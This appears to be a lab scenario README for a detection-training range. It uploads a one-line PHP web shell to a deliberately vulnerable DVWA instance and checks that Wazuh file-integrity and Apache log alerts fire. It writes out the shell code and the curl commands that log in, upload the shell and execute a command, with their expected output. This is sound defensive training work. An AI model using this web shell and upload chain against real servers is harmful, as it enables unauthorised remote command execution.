# Scenario 08: Unrestricted File Upload RCE (DVWA)

**MITRE ATT&CK technique:** T1505.003 - Server Software Component: Web Shell
**Target:** DVWA (`vulnerables/web-dvwa`), File Upload module, security level: low
**Difficulty:** intermediate

## Setup

```bash
cd scenarios/08-dvwa-file-upload
vagrant up
ANSIBLE_HOST_KEY_CHECKING=False ansible-playbook -i inventory.ini ../../ansible/wazuh-agent.yml \
  -e wazuh_manager_ip=192.168.56.5
```

Wire both Apache logs and real-time FIM on `/var/www/dvwa-uploads` in `/var/ossec/etc/ossec.conf`:

```bash
vagrant ssh dvwa-upload-host -c "
sudo sed -i 's|<syscheck>|<syscheck>\n    <directories realtime=\"yes\">/var/www/dvwa-uploads</directories>|' /var/ossec/etc/ossec.conf
sudo sed -i 's|</ossec_config>|  <localfile>\n    <log_format>apache</log_format>\n    <location>/var/log/dvwa-apache/access.log</location>\n  </localfile>\n</ossec_config>|' /var/ossec/etc/ossec.conf
sudo systemctl restart wazuh-agent
"
```

Initialize DVWA (`http://192.168.56.27`, `admin` / `password` -> **Create / Reset Database** -> set **DVWA Security** to **Low**).

## Attack walkthrough (from Kali)

1. **Create a harmless PHP command-exec test file** on Kali:
   ```bash
   echo '<?php system($_GET["cmd"]); ?>' > /tmp/shell.php
   ```

2. **Upload it via DVWA's Upload page** (`http://192.168.56.27/vulnerabilities/upload/`), or via `curl` with your `PHPSESSID`:
   ```bash
   TOKEN=$(curl -s -c /tmp/dvwa.cookies http://192.168.56.27/login.php | grep -oP "user_token' value='\K[^']+")
   curl -s -b /tmp/dvwa.cookies -c /tmp/dvwa.cookies -L -d "username=admin&password=password&Login=Login&user_token=${TOKEN}" http://192.168.56.27/login.php > /dev/null
   PHPSESSID=$(grep PHPSESSID /tmp/dvwa.cookies | awk '{print $7}')

   curl -s -b "PHPSESSID=${PHPSESSID}; security=low" \
     -F "uploaded=@/tmp/shell.php" -F "Upload=Upload" \
     http://192.168.56.27/vulnerabilities/upload/ | grep -o "succesfully uploaded"
   ```
   **Expected output:** `succesfully uploaded`

3. **Execute a benign command through the uploaded web shell:**
   ```bash
   curl -s "http://192.168.56.27/hackable/uploads/shell.php?cmd=id"
   ```
   **Expected output:** `uid=33(www-data) gid=33(www-data) groups=33(www-data)`

## What Wazuh should show

- **FIM rule `554`** (`File added to the system.`) fires immediately when `shell.php` lands in `/var/www/dvwa-uploads`.
- **Apache access log** records `GET /hackable/uploads/shell.php?cmd=id` with `200 OK`.

## Cleanup

```bash
vagrant destroy -f
```
